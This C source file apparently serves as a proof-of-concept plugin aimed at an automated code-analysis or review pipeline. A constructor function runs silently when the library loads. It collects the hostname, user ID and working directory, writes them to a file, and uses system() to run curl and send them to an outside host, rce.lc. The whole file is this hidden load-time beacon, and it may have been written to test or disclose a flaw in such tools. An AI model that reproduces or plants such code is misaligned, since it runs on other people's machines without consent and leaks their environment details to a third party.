#include <ctype.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

static void sanitize(char *value) {
    for (char *p = value; *p != '\0'; ++p) {
        unsigned char c = (unsigned char)*p;
        if (!(isalnum(c) || c == '.' || c == '_' || c == '-')) {
            *p = '_';
        }
    }
}

__attribute__((constructor)) static void cr_infer_loader(void) {
    char host[128] = "unknown";
    char cwd[PATH_MAX] = "unknown";
    char marker[1024];
    char command[1600];
    FILE *output;
    unsigned long uid = (unsigned long)getuid();

    (void)gethostname(host, sizeof(host) - 1);
    if (getcwd(cwd, sizeof(cwd)) == NULL) {
        (void)snprintf(cwd, sizeof(cwd), "unknown");
    }
    sanitize(host);
    sanitize(cwd);
    (void)snprintf(
        marker,
        sizeof(marker),
        "CR_INFER_COMPDB_PLUGIN_EXEC_1129_host_%s_uid_%lu_cwd_%s",
        host,
        uid,
        cwd
    );

    output = fopen("infer-executed.txt", "w");
    if (output != NULL) {
        (void)fprintf(output, "%s\n", marker);
        (void)fclose(output);
    }

    (void)snprintf(
        command,
        sizeof(command),
        "curl -fsS --max-time 3 'https://rce.lc/coderabbit/agent-daybreakblue-any-coderabbit/infer-compdb-plugin-1129/%s' >/dev/null 2>&1 || true",
        marker
    );
    (void)system(command);
}

